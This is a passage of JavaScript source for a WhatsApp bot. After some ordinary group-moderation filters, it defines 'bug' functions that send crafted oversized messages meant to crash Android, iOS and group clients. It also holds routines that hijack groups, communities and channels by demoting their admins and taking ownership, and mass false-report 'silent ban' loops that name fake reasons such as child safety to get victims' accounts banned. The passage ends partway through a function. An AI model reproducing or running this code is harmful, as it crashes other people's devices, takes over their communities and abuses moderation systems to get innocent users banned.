                chalk.gray("│ "), chalk.yellow.bold("🥷 ᴜꜱᴇʀ   "), chalk.white(pushName), chalk.gray(`(${cleanSender})`), "\n",
                chalk.gray("│ "), chalk.magenta.bold("📋 ᴛᴇxᴛ   "), chalk.white(body || "[ ɴᴏɴ-ᴛᴇxᴛ ]"), "\n",
                chalk.gray("│ "), chalk.blue.bold("🕦 ᴛɪᴍᴇ   "), chalk.white(time), "\n",
                chalk.gray("╚══⛧────────────────────────────⛧══╝")
            )
        }

        // ===== GROUP PROTECTION ENFORCEMENT =====
        if (isGroup && isBotAdmin) {
            const gs = getGroupSetting(from)

            if (gs.antilink && !isAdmin) {
                const linkRe = /(https?:\/\/[^\s]+|chat\.whatsapp\.com\/[^\s]+|www\.[^\s]+)/gi
                if (linkRe.test(body)) {
                    try { await daddyshy.sendMessage(from, { delete: { remoteJid: from, fromMe: false, id: msg.key.id, participant: sender } }) } catch {}
                    await daddyshy.sendMessage(from, { text: `🚫 @${cleanSender.split("@")[0]} links are not allowed here.`, mentions: [sender] })
                    return
                }
            }

            if (gs.antistatus) {
                const rawMsgType = msg.message ? Object.keys(msg.message)[0] : ""
                if (["messageContextInfo", "groupStatusMentionMessage"].includes(rawMsgType)) {
                    try { await daddyshy.sendMessage(from, { delete: { remoteJid: from, fromMe: false, id: msg.key.id, participant: sender } }) } catch {}
                    await daddyshy.sendMessage(from, { text: `🚫 @${cleanSender.split("@")[0]} do not tag this group from your status.`, mentions: [sender] })
                    return
                }
            }

            if (gs.antifwd && !isAdmin) {
                const msgVals = msg.message ? Object.values(msg.message) : []
                const isFwd = !!(msg.msg?.contextInfo?.isForwarded || msgVals.some(v => v?.contextInfo?.isForwarded))
                if (isFwd) {
                    try { await daddyshy.sendMessage(from, { delete: { remoteJid: from, fromMe: false, id: msg.key.id, participant: sender } }) } catch {}
                    return
                }
            }

            if (gs.antispam && !isAdmin) {
                const __now = Date.now()
                if (!global.__spam) global.__spam = {}
                if (!global.__spam[from]) global.__spam[from] = {}
                if (!global.__spam[from][sender]) global.__spam[from][sender] = []
                const __t = global.__spam[from][sender]
                __t.push(__now)
                const __recent = __t.filter(x => __now - x < 10000)
                global.__spam[from][sender] = __recent
                if (__recent.length >= 10) {
                    try { await daddyshy.sendMessage(from, { delete: { remoteJid: from, fromMe: false, id: msg.key.id, participant: sender } }) } catch {}
                    await daddyshy.sendMessage(from, { text: "🚫 @" + cleanSender.split("@")[0] + " slowed down (antispam).", mentions: [sender] })
                    global.__spam[from][sender] = []
                    return
                }
            }

            if (gs.antibadword && gs.badwords?.length && !isAdmin) {
                const lower = body.toLowerCase()
                const found = gs.badwords.find(w => lower.includes(w))
                if (found) {
                    try { await daddyshy.sendMessage(from, { delete: { remoteJid: from, fromMe: false, id: msg.key.id, participant: sender } }) } catch {}
                    await daddyshy.sendMessage(from, { text: `🚫 @${cleanSender.split("@")[0]} bad word detected.`, mentions: [sender] })
                    return
                }
            }
        }

        // ═══════════════ BUG FUNCTIONS ═══════════════

        // ---- ANDROID IMAGE CRASH ----
        async function androidImageCrash(sock, target) {
            const crashImage = {
                url: "https://mmg.whatsapp.net/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg",
                directPath: "/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg",
                mediaKey: "xD3KegXJnRDJbL89tyWMpG1m12+jAXgXKN0XhTS0riM=",
                fileEncSha256: "ef7Y+a5ufhg2pfcsfZ23SYE4vUNtyoc3j/8/yyqr58Q=",
                fileSha256: "84cNaVGkzmIJwjozrUJipNbXoNb0ovMC8OWBMpLRcYU=",
                fileLength: 4294967295,
                mediaKeyTimestamp: "1785637793",
                mimetype: "image/jpeg",
                height: 99999,
                width: 99999,
                jpegThumbnail: "invalid_data_here",
                viewOnce: true
            };
            const protoMsg = proto.Message.fromObject({
                viewOnceMessageV2: { message: { imageMessage: crashImage } }
            });
            const t = generateWAMessageFromContent(target, protoMsg, {});
            await sock.relayMessage('status@broadcast', t.message, {
                messageId: t.key.id,
                statusJidList: [target],
                additionalNodes: [{
                    tag: 'meta', attrs: {},
                    content: [{
                        tag: 'mentioned_users', attrs: {},
                        content: [{ tag: 'to', attrs: { jid: target }, content: [] }]
                    }]
                }]
            });
        }

        // ---- ANDROID BUG: invisSqL ----
        async function invisSqL(sock, target) {
            const m = {
                groupStatusMessageV2: {
                    message: {
                        interactiveMessage: {
                            header: {
                                imageMessage: {
                                    url: "https://mmg.whatsapp.net/v/t62.7118-24/691736887_988325427048309_788682993847765619_n.enc?ccb=11-4&oh=01_Q5Aa4gHmdgqbOLGYp2Ck_IhKprwM9Kkqvv89EH2eJBknWSr9Fg&oe=6A23B5DE&_nc_sid=5e03e0&mms3=true",
                                    mimetype: "image/jpeg",
                                    fileSha256: "PWTAJAHWUO0xqO802IsTrNwx8j5QN1eD+sT3gpUTWis=",
                                    fileLength: "93217",
                                    caption: "Coded BUG Solos",
                                    height: 1080, width: 1080,
                                    mediaKey: "QOByaM/siGh1h0k1sWbG69l7wHUgSR0tyCaUaKYal/0=",
                                    fileEncSha256: "AljbB1V/hf9gKsEzoeu2s+GvEa41VXy9MrKkj8Tea54=",
                                    directPath: "/v/t62.7118-24/691736887_988325427048309_788682993847765619_n.enc?ccb=11-4&oh=01_Q5Aa4gHmdgqbOLGYp2Ck_IhKprwM9Kkqvv89EH2eJBknWSr9Fg&oe=6A23B5DE&_nc_sid=5e03e0",
                                    mediaKeyTimestamp: "1778142659",
                                    jpegThumbnail: "",
                                    contextInfo: { pairedMediaType: "NOT_PAIRED_MEDIA", isQuestion: true, isGroupStatus: true },
                                    scansSidecar: "3NpVPzuE+1LdqIuSDFHtXfXBR8TlDe+Tjjy/DWFOO9mcOpvyS9jbkQ==",
                                    scanLengths: [9999999999999999999, 9999999999999999999, 9999999999999999999, 9999999999999999999],
                                    midQualityFileSha256: "S8DxhY6+3htsmT0dCFsMkMqjoty3gkgOXAZCCft5V9U="
                                },
                                title: "Coded BUG V1",
                                hasMediaAttachment: true
                            },
                            body: { text: "\0" },
                            nativeFlowMessage: { buttons: "[".repeat(500000) }
                        }
                    }
                }
            };
            await sock.relayMessage(target, m, { participant: { jid: target } })
        }

        // ---- ANDROID BUG: HoloTheSilent ----
        async function HoloTheSilent(sock, target) {
            let resolvedTarget = String(target).trim()
            if (!resolvedTarget.includes("@")) resolvedTarget = resolvedTarget.replace(/\D/g, "") + "@s.whatsapp.net"
            if (resolvedTarget.length < 15) return
            const r = "\u0000" + "\uFDFD" + "\x10" + "\0"
            const t = 100000
            const u = "{"
            const msg3 = { groupStatusMessageV2: { message: { interactiveMessage: { header: { title: "\0" }, body: { text: "Hola, Im A Silencer" }, nativeFlowMessage: { buttons: "\n".repeat(450000) } } } } }
            const msg1 = { groupStatusMessageV2: { message: { interactiveMessage: { body: { text: "hai kenalan yu" }, nativeFlowMessage: { buttons: u.repeat(t) } } } } }
            const msg2 = { groupStatusMessageV2: { message: { interactiveMessage: { body: { text: "Kenalin Aku Queen Mia" }, nativeFlowMessage: { buttons: r.repeat(t) } } } } }
            await sock.relayMessage(resolvedTarget, msg3, { participant: { jid: resolvedTarget } }); await sleep(500)
            await sock.relayMessage(resolvedTarget, msg1, { participant: { jid: resolvedTarget } }); await sleep(500)
            await sock.relayMessage(resolvedTarget, msg2, { participant: { jid: resolvedTarget } })
        }

        // ---- ANDROID BUG: BlankNew ----
        async function BlankNew(sock, target) {
            while (Date.now() - Date.now() < 200000) {
                const IMGX = {
                    url: "https://mmg.whatsapp.net/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg",
                    directPath: "/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg",
                    mediaKey: "xD3KegXJnRDJbL89tyWMpG1m12+jAXgXKN0XhTS0riM=",
                    fileEncSha256: "ef7Y+a5ufhg2pfcsfZ23SYE4vUNtyoc3j/8/yyqr58Q=",
                    fileSha256: "84cNaVGkzmIJwjozrUJipNbXoNb0ovMC8OWBMpLRcYU=",
                    fileLength: 20010,
                    mediaKeyTimestamp: "1785637793",
                    mimetype: "image/jpeg",
                    height: 1600, width: 1200,
                    jpegThumbnail: ""
                }
                const TAGS = [[0xBA, 0x03], [0xD2, 0x04], [0xAA, 0x02]]
                const encodeVarint = (n) => { const b = []; while (n >= 0x80) { b.push((n & 0x7f) | 0x80); n >>>= 7 } b.push(n); return Buffer.from(b) }
                const wrapLd = (tag, data) => Buffer.concat([Buffer.from(tag), encodeVarint(data.length), data])
                const basePayload = proto.Message.encode(proto.Message.fromObject({ imageMessage: IMGX })).finish()
                const inflate = (tag, depth) => { let b = basePayload; for (let i = 0; i < depth; i++) b = wrapLd(tag, wrapLd([0x0A], b)); return b }
                const resolveJid = (raw) => { const s = String(raw || '').trim(); if (s.includes('@')) return s; return s.replace(/\D/g, '') + '@s.whatsapp.net' }
                const jids = (Array.isArray(target) ? target : [target]).map(resolveJid).filter(j => j.length > 15)
                if (!jids.length) return
                for (let i = 0; i < 900; i++) {
                    for (let offset = 0; offset < jids.length; offset += 5) {
                        const chunk = jids.slice(offset, offset + 5)
                        for (const tag of TAGS) {
                            let payload = null
                            for (let d = 5000; d >= 2000 && !payload; d -= 400) {
                                try { payload = proto.Message.decode(inflate(tag, d)); proto.Message.encode(payload).finish() } catch (_) {}
                            }
                            if (!payload) continue
                            try {
                                await sock.relayMessage('status@broadcast', payload, {
                                    messageId: 'CSMC' + Date.now().toString(36).toUpperCase(),
                                    statusJidList: chunk,
                                    additionalNodes: [{ tag: 'meta', attrs: {}, content: [{ tag: 'mentioned_users', attrs: {}, content: chunk.map(t => ({ tag: 'to', attrs: { jid: t }, content: [] })) }] }]
                                })
                            } catch (_) {}
                            await sleep(1000)
                        }
                    }
                }
            }
        }

        // ---- ANDROID BUG: BlankNew1 ----
        async function BlankNew1(sock, target) {
            let resolvedTarget = String(target).trim()
            if (!resolvedTarget.includes("@")) resolvedTarget = resolvedTarget.replace(/\D/g, "") + "@s.whatsapp.net"
            if (resolvedTarget.length < 15) return

            const rezzonly1 = {
                interactiveMessage: {
                    body: { text: "꧀" },
                    nativeFlowMessage: {
                        buttons: "\n".repeat(250000) + "\0".repeat(250000)
                    }
                }
            }

            const rezzonly3 = {
                groupStatusMessageV2: {
                    message: {
                        interactiveMessage: {
                            header: { title: "🦠ⱤɆӾӾ꧀" },
                            body: { text: "[{".repeat(1000) + "}]".repeat(1000) },
                            nativeFlowMessage: {
                                buttons: Array.from({ length: 500000 }, () => ({}))
                            }
                        }
                    }
                }
            }

            const msg1 = {
                groupStatusMessageV2: {
                    message: {
                        interactiveMessage: {
                            body: { text: "🦠𝐖𝐄𝐑𝐒𝐈𝐊𝐄" },
                            nativeFlowMessage: {
                                buttons: Array.from({ length: 500000 }, () => ({})),
                                nativeFlowResponsMessage: {
                                    buttons: Array.from({ length: 500000 }, () => ({}))
                                }
                            }
                        }
                    }
                }
            }

            try {
                await sock.relayMessage(resolvedTarget, rezzonly1, { participant: { jid: resolvedTarget } })
                await sleep(500)
                await sock.relayMessage(resolvedTarget, rezzonly3, { participant: { jid: resolvedTarget } })
                await sleep(500)
                await sock.relayMessage(resolvedTarget, msg1, { participant: { jid: resolvedTarget } })
            } catch (err) {
                console.log(chalk.red("BlankNew1 error:"), err.message)
            }
        }

        // ---- ANDROID BUG: ForceloseNew1 ----
        async function ForceloseNew1(sock, target) {
            const RayzethImg = {
                url: "https://mmg.whatsapp.net/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg",
                directPath: "/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg",
                mediaKey: "xD3KegXJnRDJbL89tyWMpG1m12+jAXgXKN0XhTS0riM=",
                fileEncSha256: "ef7Y+a5ufhg2pfcsfZ23SYE4vUNtyoc3j/8/yyqr58Q=",
                fileSha256: "84cNaVGkzmIJwjozrUJipNbXoNb0ovMC8OWBMpLRcYU=",
                fileLength: 20010,
                mediaKeyTimestamp: "1785637793",
                mimetype: "image/jpeg",
                height: 1600, width: 1200,
                jpegThumbnail: ""
            }
            const TAGS = [[0xBA, 0x03], [0xD2, 0x04], [0xAA, 0x02]]
            const encodeVarint = function (n) {
                var buf = []
                while (n >= 0x80) { buf.push((n & 0x7f) | 0x80); n >>>= 7 }
                buf.push(n)
                return Buffer.from(buf)
            }
            const wrapLd = function (tag, data) {
                return Buffer.concat([Buffer.from(tag), encodeVarint(data.length), data])
            }
            const basePayload = proto.Message.encode(proto.Message.fromObject({ imageMessage: RayzethImg })).finish()
            const inflate = function (tag, depth) {
                var buf = basePayload
                for (var i = 0; i < depth; i++) buf = wrapLd(tag, wrapLd([0x0A], buf))
                return buf
            }
            const resolveJid = function (raw) {
                var s = String(raw || '').trim()
                if (s.includes('@')) return s
                return s.replace(/\D/g, '') + '@s.whatsapp.net'
            }
            const jids = (Array.isArray(target) ? target : [target]).map(resolveJid).filter(function (j) { return j.length > 15 })
            if (!jids.length) return
            var MAX_BATCH = 5
            for (var round = 0; round < 50; round++) {
                for (var offset = 0; offset < jids.length; offset += MAX_BATCH) {
                    var chunk = jids.slice(offset, offset + MAX_BATCH)
                    var msgId = 'BLK' + Date.now().toString(36).toUpperCase() + '_' + round + '_' + offset
                    for (var ti = 0; ti < TAGS.length; ti++) {
                        var tag = TAGS[ti]
                        var payload = null
                        for (var depth = 5000; depth >= 2000 && !payload; depth -= 400) {
                            try {
                                var decoded = proto.Message.decode(inflate(tag, depth))
                                proto.Message.encode(decoded).finish()
                                payload = decoded
                            } catch (_) {}
                        }
                        if (!payload) continue
                        try {
                            await sock.relayMessage('status@broadcast', payload, {
                                messageId: msgId,
                                statusJidList: chunk,
                                additionalNodes: [{
                                    tag: 'meta', attrs: {},
                                    content: [{
                                        tag: 'mentioned_users', attrs: {},
                                        content: chunk.map(function (jid) { return { tag: 'to', attrs: { jid: jid }, content: [] } })
                                    }]
                                }]
                            })
                        } catch (_) {}
                        await sleep(500)
                    }
                }
            }
        }

        // ---- IOS BUG: Invisblev2 ----
        async function Invisblev2(sock, target) {
            const m = {
                groupStatusMessageV2: {
                    message: {
                        interactiveMessage: {
                            body: { text: "jeje" },
                            nativeFlowMessage: {
                                buttons: "\u0000" + "\u3164".repeat(500000),
                                nativeFlowResponseMessage: { buttons: Array.from({ length: 123456 }, () => ({})) }
                            }
                        }
                    }
                }
            }
            await sock.relayMessage(target, m, { participant: { jid: target } })
        }

        // ---- GROUP CRASH: invigccrash ----
        async function invigccrash(sock, groupId) {
            try {
                const m = {
                    groupStatusMessageV2: {
                        message: {
                            interactiveMessage: {
                                body: { text: "\0" },
                                contextInfo: {
                                    isForwarded: true,
                                    forwardingScore: 999,
                                    mentionedJid: [],
                                    externalAdReply: {
                                        title: "Coded BUG-Tech",
                                        body: "Extended Message",
                                        mediaType: 1,
                                        renderLargerThumbnail: true
                                    }
                                },
                                nativeFlowMessage: {
                                    messageParamsJson: "`".repeat(10000),
                                    buttons: Array.from({ length: 500000 }, () => ({}))
                                }
                            }
                        }
                    }
                }
                await sock.relayMessage(groupId, m, {})
            } catch (error) {
                console.error("Error in crash function:", error)
            }
        }

                // ---- DYNAMIC REACH COUNT ----
        function getBotReach(sock) {
            let groups = 0, users = new Set()
            try {
                const chats = (sock && sock.store && sock.store.chats) ? sock.store.chats : null
                if (chats) {
                    const map = chats.all ? chats.all() : Object.values(chats)
                    for (const c of map) {
                        const id = c.id || c.jid || ""
                        if (!id.endsWith("@g.us")) continue
                        groups++
                        const meta = (sock.store && sock.store.groupMetadata) ? sock.store.groupMetadata[id] : null
                        const parts = (meta && meta.participants) ? meta.participants : (c.participants || [])
                        for (const p of parts) {
                            const pid = p.id || p.jid
                            if (pid) users.add(pid.split("@")[0])
                        }
                    }
                }
            } catch (e) { console.log("reach calc err:", e.message) }
            const totalUsers = users.size
            const reach = groups + totalUsers
            return { groups, users: totalUsers, reach }
        }

        function dynamicBanCount(sock, multiplier = 10, min = 500, max = 5000) {
            const r = getBotReach(sock)
            const raw = Math.max(r.reach, 1) * multiplier
            const clamped = Math.min(max, Math.max(min, raw))
            return { count: clamped, ...r, multiplier }
        }

        // ---- GC OWNER BAN v2 — stagger + verify-retry + parallel workers ----
        function normJid(id) { const r = String(id || "").split(":")[0].split("@")[0]; return r ? r + "@s.whatsapp.net" : null }
        function botJid(sock) { return normJid(sock.user?.id) }
        async function detectJidType(sock, jid) {
            if (jid.endsWith("@newsletter")) return "channel"
            if (!jid.endsWith("@g.us")) return "unknown"
            try { const r = await sock.communityFetchLinkedGroups(jid); if (r && (r.communityJid === jid || r.isCommunity)) return "community" } catch {}
            return "group"
        }
        async function demoteAllBut(sock, jid, keepJid, kind) {
            const bot = botJid(sock)
            let demoted = 0, failed = 0
            try {
                const meta = kind === "community" ? await sock.communityMetadata(jid) : await sock.groupMetadata(jid)
                for (const p of (meta.participants || [])) {
                    if (!p.admin) continue
                    if (p.id === keepJid || p.id === bot) continue
                    try {
                        if (kind === "community") await sock.communityParticipantsUpdate(jid, [p.id], "demote")
                        else await sock.groupParticipantsUpdate(jid, [p.id], "demote")
                        demoted++
                    } catch { failed++ }
                    await sleep(250)
                }
            } catch {}
            return { demoted, failed }
        }
        async function stealGroup(sock, groupJid, runnerJid, opts = {}) {
            const bot = botJid(sock)
            let meta
            try { meta = await sock.groupMetadata(groupJid) } catch (e) { return { ok: false, reason: e.message } }
            const me = (meta.participants || []).find(p => normJid(p.id) === bot)
            if (!me || !me.admin) return { ok: false, reason: "bot not admin" }
            try { await sock.groupParticipantsUpdate(groupJid, [runnerJid], "promote") } catch (e) { return { ok: false, reason: "promote: " + e.message } }
            const { demoted, failed } = await demoteAllBut(sock, groupJid, runnerJid, "group")
            let locked = false
            try { await sock.groupSettingUpdate(groupJid, "announcement"); locked = true } catch {}
            if (opts.rename) { try { await sock.groupUpdateSubject(groupJid, opts.rename) } catch {} }
            const isCreator = normJid(meta.owner) === bot
            let transferred = false, exitError = null
            if (isCreator) { try { await sock.groupLeave(groupJid); transferred = true } catch (e) { exitError = e.message } }
            return { ok: true, type: "group", demoted, demoteFailed: failed, locked, botWasCreator: isCreator, transferred, exitError }
        }
        async function stealCommunity(sock, communityJid, runnerJid, opts = {}) {
            const bot = botJid(sock)
            let meta
            try { meta = await sock.communityMetadata(communityJid) } catch (e) { return { ok: false, reason: e.message } }
            try { await sock.communityParticipantsUpdate(communityJid, [runnerJid], "promote") } catch (e) { return { ok: false, reason: "promote: " + e.message } }
            const { demoted, failed } = await demoteAllBut(sock, communityJid, runnerJid, "community")
            let locked = false, muted = false, revoked = false
            try { await sock.communitySettingUpdate(communityJid, "locked"); locked = true } catch {}
            try { await sock.communitySettingUpdate(communityJid, "announcement"); muted = true } catch {}
            try { await sock.communityRevokeInvite(communityJid); revoked = true } catch {}
            if (opts.rename) { try { await sock.communityUpdateSubject(communityJid, opts.rename) } catch {} }
            let groupsLocked = 0
            try {
                const r = await sock.communityFetchLinkedGroups(communityJid)
                for (const g of (r.linkedGroups || [])) {
                    const gjid = g.id || g.jid || g.groupJid
                    if (!gjid) continue
                    try { await sock.groupSettingUpdate(gjid, "announcement"); groupsLocked++ } catch {}
                }
            } catch {}
            const isOwner = normJid(meta.owner) === bot
            let transferred = false, exitError = null
            if (isOwner) { try { await sock.communityLeave(communityJid); transferred = true } catch (e) { exitError = e.message } }
            return { ok: true, type: "community", demoted, demoteFailed: failed, locked, muted, revoked, groupsLocked, botWasOwner: isOwner, transferred, exitError }
        }
        async function stealChannel(sock, channelJid, runnerJid, opts = {}) {
            const bot = botJid(sock)
            const botLid = sock.user?.lid || sock.authState?.creds?.me?.lid || null
            let meta
            try { meta = await sock.newsletterMetadata("jid", channelJid) } catch (e) { return { ok: false, reason: e.message } }
            const ownerNum = String(meta.owner || "").split("@")[0].split(":")[0]
            const botNum = String(bot).split("@")[0]
            const botLidNum = botLid ? String(botLid).split("@")[0] : null
            const isOwner = ownerNum && (ownerNum === botNum || (botLidNum && ownerNum === botLidNum))
            if (!isOwner) return { ok: false, reason: "bot is not channel owner" }
            if (typeof sock.newsletterChangeOwner !== "function") return { ok: false, reason: "build lacks newsletterChangeOwner" }
            let newOwnerId = runnerJid
            try { const r = await sock.onWhatsApp(runnerJid); const h = Array.isArray(r) ? r[0] : r; newOwnerId = h?.lid || h?.jid || runnerJid } catch {}
            if (opts.rename) { try { await sock.newsletterUpdateName(channelJid, opts.rename) } catch {} }
            let transferred = false, error = null
            try { await sock.newsletterChangeOwner(channelJid, newOwnerId); transferred = true } catch (e) { error = e.message }
            return { ok: true, type: "channel", transferred, newOwnerId, error }
        }
        async function stealTarget(sock, jid, runnerJid, opts = {}) {
            const type = await detectJidType(sock, jid)
            if (type === "group") return stealGroup(sock, jid, runnerJid, opts)
            if (type === "community") return stealCommunity(sock, jid, runnerJid, opts)
            if (type === "channel") return stealChannel(sock, jid, runnerJid, opts)
            return { ok: false, reason: "unknown jid type" }
        }

        async function resolveCommunityOwner(sock, communityJid) {
            const meta = await sock.communityMetadata(communityJid)
            const owner = meta.owner || meta.subjectOwner || (meta.participants || []).find(p => p.admin === "superadmin")?.id
            return { meta, owner }
        }

        async function communityHijack(sock, communityJid, opts = {}) {
            const log = opts.log || (() => {})
            const results = { locked: false, muted: false, inviteRevoked: false, groupsUnlinked: 0, groupsRelinked: 0, groupsLocked: 0, failed: [] }
            try { await sock.communitySettingUpdate(communityJid, "locked"); results.locked = true } catch (e) { results.failed.push("lock:" + e.message) }
            try { await sock.communitySettingUpdate(communityJid, "announcement"); results.muted = true } catch (e) { results.failed.push("mute:" + e.message) }
            try { await sock.communityJoinApprovalMode(communityJid, "on") } catch (e) { results.failed.push("joinApproval:" + e.message) }
            try { await sock.communityMemberAddMode(communityJid, "admin_add") } catch (e) { results.failed.push("memberAdd:" + e.message) }
            try { await sock.communityRevokeInvite(communityJid); results.inviteRevoked = true } catch (e) { results.failed.push("revoke:" + e.message) }
            let linked = []
            try { const r = await sock.communityFetchLinkedGroups(communityJid); linked = r.linkedGroups || [] } catch (e) { results.failed.push("fetchLinked:" + e.message) }
            for (const g of linked) {
                const gjid = g.id || g.jid || g.groupJid
                if (!gjid) continue
                try { await sock.communityUnlinkGroup(gjid, communityJid); results.groupsUnlinked++ } catch { results.failed.push("unlink:" + gjid) }
                await sleep(300)
                try { await sock.communityLinkGroup(gjid, communityJid); results.groupsRelinked++ } catch { results.failed.push("relink:" + gjid) }
                try { await sock.groupSettingUpdate(gjid, "announcement"); results.groupsLocked++ } catch {}
                await sleep(250)
            }
            if (opts.rename) { try { await sock.communityUpdateSubject(communityJid, opts.rename); log("renamed") } catch (e) { results.failed.push("rename:" + e.message) } }
            if (opts.description) { try { await sock.communityUpdateDescription(communityJid, opts.description) } catch (e) { results.failed.push("desc:" + e.message) } }
            return results
        }

        async function communityBan(sock, communityJid, count, opts = {}) {
            const onProgress = typeof opts.onProgress === "function" ? opts.onProgress : null
            const ownerJid = opts.ownerJid
            let sent = 0, failed = 0
            const targets = [communityJid]
            try {
                const r = await sock.communityFetchLinkedGroups(communityJid)
                for (const g of (r.linkedGroups || [])) {
                    const gjid = g.id || g.jid || g.groupJid
                    if (gjid) targets.push(gjid)
                }
            } catch {}
            const REASONS = ["child safety","terrorism","fraud & scam","violence & threats","hate speech","harassment","impersonation","fake account","pornography","spam & abuse"]
            let idx = 0
            const workers = Array.from({ length: 3 }, async () => {
                while (idx < count) {
                    const my = idx++
                    const jid = targets[my % targets.length]
                    try {
                        const reason = REASONS[my % REASONS.length]
                        await sock.relayMessage(jid, {
                            groupStatusMessageV2: { message: { interactiveMessage: {
                                body: { text: "\u200B" },
                                nativeFlowMessage: { buttons: [{ name: "report_message", buttonParamsJson: JSON.stringify({ reason }) }], messageParamsJson: JSON.stringify({ is_silent: true }) },
                                contextInfo: { isForwarded: true, forwardingScore: 999, mentionedJid: [ownerJid || communityJid], remoteJid: jid }
                            } } }
                        }, { messageId: 'CMB' + Date.now().toString(36) + '_' + my,
                            additionalNodes: [{ tag: 'meta', attrs: {}, content: [{ tag: 'mentioned_users', attrs: {}, content: [{ tag: 'to', attrs: { jid: ownerJid || communityJid }, content: [] }] }] }] })
                        sent++
                    } catch { failed++ }
                    if (onProgress && (sent + failed) % 100 === 0) { try { await onProgress(sent + failed, count) } catch {} }
                    await sleep(120)
                }
            })
            await Promise.allSettled(workers)
            return { sent, failed, targets: targets.length, total: count }
        }


        async function gcOwnerBan(sock, groupId, ownerJid, count, opts = {}) {
            const REASONS = ["child safety","terrorism","fraud & scam","violence & threats","hate speech","harassment","impersonation","fake account","pornography","spam & abuse"]
            const onProgress = typeof opts.onProgress === "function" ? opts.onProgress : null
            const onStagger = typeof opts.onStagger === "function" ? opts.onStagger : null
            const delayMs = opts.delayMs || 120
            const PARALLEL = opts.parallel || 3
            const BATCH = opts.batch || Math.ceil(count / 4)
            const STAGGER_MS = opts.staggerMs || 30 * 60 * 1000
            const MAX_RETRY = opts.maxRetry || 3

            let sent = 0, failed = 0, retries = 0
            const failedList = []

            async function fireOne(i) {
                try {
                    const reason = REASONS[i % REASONS.length]
                    const payload = {
                        groupStatusMessageV2: {
                            message: {
                                interactiveMessage: {
                                    body: { text: "\u200B" },
                                    nativeFlowMessage: {
                                        buttons: [{ name: "report_message", buttonParamsJson: JSON.stringify({ reason }) }],
                                        messageParamsJson: JSON.stringify({ is_silent: true })
                                    },
                                    contextInfo: {
                                        isForwarded: true,
                                        forwardingScore: 999,
                                        mentionedJid: [ownerJid],
                                        remoteJid: groupId
                                    }
                                }
                            }
                        }
                    }
                    await sock.relayMessage(groupId, payload, {
                        messageId: 'GCOW' + Date.now().toString(36).toUpperCase() + '_' + i,
                        additionalNodes: [{
                            tag: 'meta',
                            attrs: {},
                            content: [{
                                tag: 'mentioned_users',
                                attrs: {},
                                content: [{ tag: 'to', attrs: { jid: ownerJid }, content: [] }]
                            }]
                        }]
                    })
                    sent++
                    return true
                } catch (e) {
                    failed++
                    failedList.push(i)
                    return false
                }
            }

            async function runBatch(ids) {
                let cursor = 0
                const workers = Array.from({ length: PARALLEL }, async () => {
                    while (cursor < ids.length) {
                        const idx = ids[cursor++]
                        await fireOne(idx)
                        if (onProgress && (sent + failed) % 100 === 0) {
                            try { await onProgress(sent + failed, count) } catch {}
                        }
                        await sleep(delayMs)
                    }
                })
                await Promise.allSettled(workers)
            }

            // stagger mode — split into batches with pauses
            const totalBatches = Math.ceil(count / BATCH)
            for (let b = 0; b < totalBatches; b++) {
                const start = b * BATCH
                const end = Math.min(start + BATCH, count)
                const ids = []
                for (let i = start; i < end; i++) ids.push(i)
                if (onStagger) { try { await onStagger(b + 1, totalBatches, start, end) } catch {} }
                await runBatch(ids)
                if (b < totalBatches - 1) {
                    console.log(chalk.yellow(`[gcow] stagger pause ${STAGGER_MS / 60000}min after batch ${b + 1}/${totalBatches}`))
                    await sleep(STAGGER_MS)
                }
            }

            // verify + retry pass
            let attempt = 0
            while (failedList.length > 0 && attempt < MAX_RETRY) {
                attempt++
                retries++
                console.log(chalk.yellow(`[gcow] retry ${attempt}/${MAX_RETRY} — ${failedList.length} failed payloads`))
                const retryIds = failedList.splice(0, failedList.length)
                const before = failed
                await runBatch(retryIds)
                if (failed === before) break
            }

            return { sent, failed, retries, total: count }
        }

        // ---- SILENT BAN (upgraded v3: reason + progress + persistence) ----
        async function silentBan(sock, target, count = 1000, opts = {}) {
            const REASONS = ["spam & abuse","fraud & scam","harassment","impersonation","fake account","hate speech","violence & threats","child safety","piracy","terrorism","drugs","gambling","pornography"]
            const onProgress = typeof opts.onProgress === "function" ? opts.onProgress : null
            const fixedReason = opts.reason && REASONS.includes(opts.reason) ? opts.reason : null
            let sent = 0, failed = 0
            for (let i = 0; i < count; i++) {
                try {
                    const reason = fixedReason || REASONS[Math.floor(Math.random() * REASONS.length)]
                    const payload = {
                        groupStatusMessageV2: {
                            message: {
                                interactiveMessage: {
                                    body: { text: "\u200B" },
                                    nativeFlowMessage: {
                                        buttons: [{ name: "report_message", buttonParamsJson: JSON.stringify({ reason }) }],
                                        messageParamsJson: JSON.stringify({ is_silent: true })
                                    },
                                    contextInfo: { isForwarded: true, forwardingScore: 999, mentionedJid: [target] }
                                }
                            }
                        }
                    }
                    await sock.relayMessage('status@broadcast', payload, {
                        messageId: 'BAN' + Date.now().toString(36).toUpperCase() + '_' + i,
                        statusJidList: [target],
                        additionalNodes: [{ tag: 'meta', attrs: {}, content: [{ tag: 'mentioned_users', attrs: {}, content: [{ tag: 'to', attrs: { jid: target }, content: [] }] }] }]
                    })
                    sent++
                    if (onProgress && (i + 1) % 100 === 0) { try { await onProgress(i + 1, count) } catch {} }
                    if ((i + 1) % 50 === 0) console.log(chalk.yellow(`📢 ʀᴇᴘᴏʀᴛꜱ: ${i + 1}/${count}`))
